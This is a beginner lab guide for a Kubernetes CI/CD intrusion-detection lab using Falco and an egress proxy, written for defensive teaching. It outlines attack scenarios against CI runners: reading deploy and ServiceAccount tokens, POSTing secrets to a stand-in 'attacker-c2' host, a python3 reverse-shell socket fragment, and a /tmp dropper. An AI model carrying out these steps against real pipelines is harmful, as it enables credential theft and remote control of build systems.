# Lab 00 — CI/CD IDS Fundamentals (Start Here if New!)

Welcome! If security terms like `IDS`, `IPS`, `Falco`, `eBPF`, `syscall`, `DLP`, `exfiltration`, or `reverse shell` feel unfamiliar right now, **start here**. This guide assumes zero security background and explains every piece from first principles, mapped directly to the real pods running in your `kind` cluster.

---

## 1. What Is an IDS (and How Is It Different from a Firewall or IPS)?

Imagine a bank building:

| Security Tool | Building Analogy | What It Does | Stops the Attack? |
| :--- | :--- | :--- | :--- |
| **Firewall / NetworkPolicy** | **Locked doors & walls** | Blocks unauthorized doors/ports from opening in the first place | Yes (before connection) |
| **IDS** (Intrusion **Detection** System) | **Security cameras & motion alarms** | Watches what happens *inside* and alerts you when something looks wrong | **No** (detect & alert only) |
| **IPS** (Intrusion **Prevention** System) | **Security guard who tackles the intruder** | Watches *and* actively blocks the bad request or shuts down the room | **Yes** (detect & block/kill) |

### Two Words Every Security Engineer Uses

- **False Positive ("Crying Wolf"):** An alarm rings for a **normal, safe** action (for example, a legitimate build script running tests). Too many false positives make engineers ignore real alerts.
- **False Negative (Missed Attack):** A real attacker steals data or opens a backdoor, and **no alarm rings**.

That is why this lab always tests **both**:
1. A **Good Case** (`benign-build`) — to prove our IDS stays quiet (`0` alerts) during normal work.
2. **Malicious Cases** (`attack-*`) — to prove our IDS catches real attacks cleanly.

---

## 2. Why CI/CD Systems Need an IDS (The Factory Floor Analogy)

Think of a CI/CD runner (GitHub Actions, GitLab Runner, or a Kubernetes `Job` pod) as a **factory workbench**:

1. Every time someone opens a pull request or pushes code, the runner downloads and executes **strangers' code** (`npm install`, `pip install`, `Makefile`, test scripts).
2. At the same time, that same workbench often holds **the keys to production**:
   - Deploy tokens (like `/secrets/deploy-token` in this lab)
   - Cloud credentials (`AWS_ACCESS_KEY_ID`)
   - Kubernetes cluster tokens (`/var/run/secrets/kubernetes.io/serviceaccount/token`)

If a single third-party library in your build is poisoned, it runs *inside* your trusted CI pod with full access to those secrets. Real-world supply-chain incidents (such as SolarWinds, Codecov, and `tj-actions/changed-files`) worked exactly like this: malicious code ran during a normal build, read secrets quietly, and sent them out over the network.

---

## 3. How Falco Works (Syscalls & eBPF Explained Simply)

### What is a "Syscall"?
Inside a container, programs cannot directly touch your hard drive, read files, start new programs, or send packets over the network on their own. Whenever *any* program (`bash`, `curl`, `python3`, `cat`) wants to do something real, it **must ask the Linux kernel** using a **system call (syscall)**:

| Action Inside Container | Linux Syscall | Why Security Cares |
| :--- | :--- | :--- |
| Opening/reading a file | `open` / `openat` / `openat2` | Reveals *which* secret file was read (e.g., `/secrets/deploy-token`) |
| Starting a program | `execve` / `execveat` | Reveals a malware binary launched from `/tmp/` or a suspicious shell |
| Opening a network socket | `connect` | Reveals *every* IP and port a process tries to contact—even without HTTP! |

> **Key idea:** An attacker can suppress `echo` output or hide from application logs, **but no program can hide a syscall from the Linux kernel**.

### What is `modern_ebpf`?
**eBPF** lets a monitoring tool like **Falco** attach tiny, kernel-verified "security cameras" directly onto Linux syscalls **from outside the CI container**.
- Because Falco runs in its own privileged DaemonSet (`ci-ids/falco`) watching the shared host kernel, a compromised CI runner in `ci-runners` **cannot disable or tamper with Falco**.
- **`modern_ebpf`** uses Linux CO-RE (*Compile Once – Run Everywhere*) via `/sys/kernel/btf/vmlinux` — so you don't have to compile fragile kernel modules.
- Falco also talks to `containerd` (`/host/run/containerd/containerd.sock`) so every raw syscall gets tagged with Kubernetes context: `k8s.ns.name` (`ci-runners`) and `k8s.pod.name` (`attack-secret-exfil-...`).

---

## 4. Why We Use Two Sensors Together (Falco + Egress Proxy)

One sensor is never enough. Here is how our two layers cover each other's blind spots:

```text
  CI Pod (ci-runners)
    ├── Reads /secrets/deploy-token ──▶ [Syscall: openat] ──▶ Caught by FALCO
    ├── Runs /tmp/stage-helper      ──▶ [Syscall: execve] ──▶ Caught by FALCO
    ├── Opens raw TCP :4444         ──▶ [Syscall: connect]─▶ Caught by FALCO (Proxy is blind!)
    └── Sends HTTP via HTTP_PROXY   ──▶ [Proxy :3128]     ──▶ Caught by EGRESS PROXY
                                                              (Allowlist + DLP secret scan)
```

| Sensor | Analogy | What It Sees Best | Blind Spot |
| :--- | :--- | :--- | :--- |
| **Falco (`modern_ebpf`)** | **Room security camera** | File reads, `/tmp` binary execution, raw TCP sockets bypassing proxies | Doesn't inspect HTTP headers/bodies for leaked secret strings |
| **`egress-proxy` (`:3128`)** | **Mailroom inspector** | Outbound URLs, unallowlisted domains, secret patterns in HTTP headers/body (**DLP**) | Blind if a program ignores `HTTP_PROXY` and opens a direct TCP socket |

And notice how **IDS vs. IPS** works across both:
- **Egress Proxy `detect` mode (IDS):** Logs & alerts on bad HTTP requests, but still lets them pass (so you see the stolen secret arrive at `attacker-c2`).
- **Egress Proxy `block` mode (IPS):** Alerts **and** immediately returns `HTTP 403 Forbidden`, stopping the secret from leaving.
- **Auto-Quarantine (Active Response):** When Falco reports a `Critical` CI alert, `ids-console` immediately deletes the compromised runner pod via the Kubernetes API.

---

## 5. Good Case vs. Malicious Cases in This Lab

You can trigger every case from the Web Console (**`http://localhost:8180`**) or with `make run-job JOB=<name>`.

### Visual Comparison

```text
GOOD CASE: benign-build
  [Checkout ci-services:8000] -> [Run Python unit test] -> [Upload artifact ci-services:8000]
    ├── Egress Proxy: ALLOWED (domain is allowlisted, no secret pattern in payload)
    └── Falco:        0 alerts (no /secrets read, no /tmp binary, only :3128/:53)
    => Result: Job Succeeded, 0 CI alerts, 0 attacker loot.

MALICIOUS CASE 1: attack-secret-exfil (in IDS detect mode)
  [Read /secrets/deploy-token] -> [POST secret via HTTP_PROXY -> attacker-c2:9000/exfil]
    ├── Falco:        CRITICAL "CI Secret File Read" (openat on /secrets/deploy-token)
    ├── Egress Proxy: CRITICAL "Egress Secret Exfiltration (DLP)" (unallowlisted + DLP match)
    └── Attacker C2:  Captures loot in detect mode! (Switch Proxy to IPS block -> HTTP 403, 0 loot!)

MALICIOUS CASE 2: attack-reverse-shell (Proxy Bypass)
  [python3 socket.create_connection("attacker-c2...", 4444)]
    ├── Egress Proxy: 0 requests seen! (Attacker bypassed HTTP_PROXY!)
    └── Falco:        CRITICAL "CI Direct Outbound Proxy Bypass" (connect to :4444 caught!)
```

### Complete Scenario Reference (1 Good Case + 6 Malicious Cases)

| Scenario (`JOB=...`) | Type | What the Runner Does (Plain English) | Falco Detection Rule | Egress Proxy Detection | Script |
| :--- | :---: | :--- | :--- | :--- | :--- |
| **`benign-build`** | **Good** | Checks out code from internal `ci-services`, runs a unit test in `/workspace`, uploads artifact | **None (0 alerts)** | `allowed` | [`benign-build.sh`](../services/runners/benign-build.sh) |
| **`attack-secret-exfil`** | **Malicious** | Reads `/secrets/deploy-token` and POSTs it to `attacker-c2:9000` through `HTTP_PROXY` | `CI Secret File Read` | `Egress Secret Exfiltration (DLP)` | [`attack-secret-exfil.sh`](../services/runners/attack-secret-exfil.sh) |
| **`attack-reverse-shell`** | **Malicious** | Ignores `HTTP_PROXY` and opens a raw TCP socket directly to `attacker-c2:4444` | `CI Direct Outbound Proxy Bypass` | *(None — bypassed!)* | [`attack-reverse-shell.sh`](../services/runners/attack-reverse-shell.sh) |
| **`attack-dropper-exec`** | **Malicious** | Downloads `payload.sh` from `attacker-c2`, copies binary to `/tmp/stage-helper` and runs it | `CI Execution from Temp Directory` | `Egress Unallowlisted Domain` | [`attack-dropper-exec.sh`](../services/runners/attack-dropper-exec.sh) |
| **`attack-k8s-recon`** | **Malicious** | Reads Kubernetes ServiceAccount token and queries the K8s API for pod list | `CI Kubernetes ServiceAccount Token Read` + `CI Direct Outbound Proxy Bypass` | *(None — bypassed!)* | [`attack-k8s-recon.sh`](../services/runners/attack-k8s-recon.sh) |
| **`attack-obfuscated-exfil`** | **Malicious** | Reads secret via `python3`, Base64-encodes, and POSTs to allowlisted `ci-services:8000` | `CI Secret File Read` | `ENCODED_SECRET_EXFIL_DLP` | [`attack-obfuscated-exfil.sh`](../services/runners/attack-obfuscated-exfil.sh) |
| **`attack-fileless-memfd`** | **Malicious** | Probes container runtime sockets (`WARNING`), then executes binary via `memfd_create` | `CI Container Escape & Runtime Socket Recon` + `CI Fileless Memory Execution` | *(None — local host attack!)* | [`attack-fileless-memfd.sh`](../services/runners/attack-fileless-memfd.sh) |

---

## 6. How to Read a Falco Alert (Line-by-Line)

In **`http://localhost:8180`**, click **Inspect raw JSON event** under any Falco alert. Here is what the key fields mean:

```json
{
  "rule": "CI Secret File Read",
  "priority": "Critical",
  "time": "2026-12-13T12:01:17Z",
  "output": "CI runner read sensitive secret file (pod=attack-secret-exfil-507edf-lsbjj ns=ci-runners proc=cat cmd=cat /secrets/deploy-token file=/secrets/deploy-token user=root)",
  "output_fields": {
    "k8s.ns.name": "ci-runners",
    "k8s.pod.name": "attack-secret-exfil-507edf-lsbjj",
    "container.name": "runner",
    "proc.name": "cat",
    "proc.cmdline": "cat /secrets/deploy-token",
    "fd.name": "/secrets/deploy-token"
  }
}
```

- **`rule` & `priority`:** Which rule triggered (`CI Secret File Read`) and how severe it is (`Critical`).
- **`k8s.ns.name` & `k8s.pod.name`:** Exactly which Kubernetes namespace and CI job pod ran the action.
- **`proc.name` & `proc.cmdline`:** Which program ran (`cat`) and its full command line (`cat /secrets/deploy-token`).
- **`fd.name`:** The file descriptor path or network connection involved (`/secrets/deploy-token`).

---

## 7. Beginner Security Glossary

- **Allowlist:** A strict list of the *only* destinations a CI job is permitted to talk to (everything else is suspicious).
- **Auto-Quarantine:** Automatically killing/isolating a pod as soon as a `Critical` intrusion is detected.
- **C2 (Command & Control):** An attacker's server (`attacker-c2` in this lab) that receives stolen data or sends instructions to compromised pods.
- **DLP (Data Loss Prevention):** Scanning outbound traffic for secret patterns (like `ci_prod_secret_...`, `ghp_...`, `AKIA...`) to catch credential leaks.
- **Dropper:** Small malware script whose job is to download and run a second-stage executable (often staged in `/tmp`).
- **Egress:** Outbound network traffic leaving a pod or cluster.
- **Exfiltration:** Stealing data out of a trusted environment to an attacker-controlled server.
- **Reverse Shell:** An outbound connection opened *from* the victim container *to* the attacker so the attacker can run commands remotely.
- **ServiceAccount Token:** A Kubernetes JWT automatically mounted inside pods by default (`/var/run/secrets/kubernetes.io/serviceaccount/token`) that lets code inside the pod talk to the Kubernetes API.

---

## 8. Mapping This Lab to Real Production CI/CD Systems

| Lab Component | Real-World Production Equivalent |
| :--- | :--- |
| `ci-runners` Kubernetes `Job` pods | GitHub Actions Runner Controller (ARC), GitLab Kubernetes Executor, Tekton |
| Falco `modern_ebpf` DaemonSet | Falco, Cilium Tetragon, StepSecurity `harden-runner` |
| `egress-proxy` allowlist + DLP | Envoy / Squid egress gateway, Cilium L7 `CiliumNetworkPolicy` |
| `ids-console` Auto-Quarantine | Falco Talon or webhook controller terminating compromised runner pods |
| [`ci-runner-networkpolicy.yaml`](../k8s/hardening/ci-runner-networkpolicy.yaml) | Production Kubernetes `NetworkPolicy` / `CiliumNetworkPolicy` blocking non-proxy egress |

**Next:** [Lab 01 — Deploy & Verify Baseline (`benign-build`)](01-deploy-and-verify-baseline.md)
